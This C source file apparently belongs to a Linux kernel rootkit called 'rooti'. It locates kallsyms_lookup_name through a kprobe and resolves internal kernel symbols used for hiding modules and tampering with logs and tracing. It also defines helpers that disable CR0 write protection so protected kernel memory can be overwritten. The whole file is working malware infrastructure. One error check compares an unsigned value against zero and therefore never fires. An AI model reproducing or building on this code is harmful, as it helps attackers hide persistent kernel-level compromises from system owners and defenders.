#include <linux/kprobes.h>
#include <linux/printk.h>
#include <linux/seq_file.h>
#include <linux/mutex_types.h>
#include <linux/notifier.h>
#include <linux/module.h>
#include <linux/bpf.h>
#include <net/sock.h>
#include "utils.h"

#define ROOTI_RESOLVE_SYM(repo, var, symbol, type)  \
repo.var = (type)repo.kallsyms_lookup_name(symbol); \
if (repo.var == NULL) {                             \
    ROOTI_DEBUG("unresolved symbol: '%s'", symbol); \
    return -ENOENT;                                 \
}

#define ROOTI_RESOLVE_FUNC(repo, var, symbol, return_type, ...) \
ROOTI_RESOLVE_SYM(repo, var, symbol, return_type(*)(__VA_ARGS__))

struct rooti_syms_repo rooti_syms;

// Since kernel version 5.7.7 kallsyms_lookup_name() is no longer exported to out-of-tree modules.
// We can work around this by probing the function, which will find us its memory address.
static unsigned long rooti_resolve_kln_addr(void)
{
    struct kprobe kp;
    unsigned long addr;
    int err;

    memset(&kp, 0, sizeof(kp));
    kp.symbol_name = "kallsyms_lookup_name";

    err = register_kprobe(&kp);
    if (err) {
        ROOTI_DEBUG("register_kprobe() failed: %d", err);
        return err;
    }

    addr = (unsigned long)kp.addr;
    unregister_kprobe(&kp);

    return addr;
}

int rooti_syms_resolve(void)
{
    unsigned long addr;

    addr = rooti_resolve_kln_addr();
    if (addr < 0)
        return addr;
    rooti_syms.kallsyms_lookup_name = (unsigned long (*)(const char *))addr;

    ROOTI_RESOLVE_SYM(rooti_syms, tainted_mask, "tainted_mask", unsigned long *);
    ROOTI_RESOLVE_SYM(rooti_syms, kallsyms_op, "kallsyms_op", struct seq_operations *);
    ROOTI_RESOLVE_SYM(rooti_syms, show_ftrace_seq_ops, "show_ftrace_seq_ops", struct seq_operations *);
    ROOTI_RESOLVE_SYM(rooti_syms, module_mutex, "module_mutex", struct mutex *);
    ROOTI_RESOLVE_SYM(rooti_syms, module_notify_list, "module_notify_list", struct blocking_notifier_head *);

    ROOTI_RESOLVE_FUNC(rooti_syms, do_syslog, "do_syslog", int , int, char *, int, int);
    ROOTI_RESOLVE_FUNC(rooti_syms, mod_sysfs_teardown, "mod_sysfs_teardown", void, struct module *);
    ROOTI_RESOLVE_FUNC(rooti_syms, module_arch_cleanup, "module_arch_cleanup", void, struct module *);
    ROOTI_RESOLVE_FUNC(rooti_syms, module_unload_free, "module_unload_free", void, struct module *);
    ROOTI_RESOLVE_FUNC(rooti_syms, module_destroy_params, "module_destroy_params", void, const struct kernel_param *, unsigned);
    ROOTI_RESOLVE_FUNC(rooti_syms, mod_tree_remove, "mod_tree_remove", void, struct module *);
    ROOTI_RESOLVE_FUNC(rooti_syms, module_bug_cleanup, "module_bug_cleanup", void, struct module *);
    ROOTI_RESOLVE_FUNC(rooti_syms, module_arch_freeing_init, "module_arch_freeing_init", void, struct module *);
   	ROOTI_RESOLVE_FUNC(rooti_syms, klp_module_going, "klp_module_going", void, struct module *);
    ROOTI_RESOLVE_FUNC(rooti_syms, ftrace_release_mod, "ftrace_release_mod", void, struct module *);
    ROOTI_RESOLVE_FUNC(rooti_syms, __sk_attach_prog, "__sk_attach_prog", int , struct bpf_prog *, struct sock *);

    return 0;
}

static inline void rooti_force_write_cr0(unsigned long val)
{
    unsigned long __force_order;

    asm volatile("mov %0, %%cr0" : "+r"(val), "+m"(__force_order));
}

inline void rooti_memory_protect(void)
{
    rooti_force_write_cr0(read_cr0() | (X86_CR0_WP));
}

inline void rooti_memory_unprotect(void)
{
    rooti_force_write_cr0(read_cr0() & (~X86_CR0_WP));
}
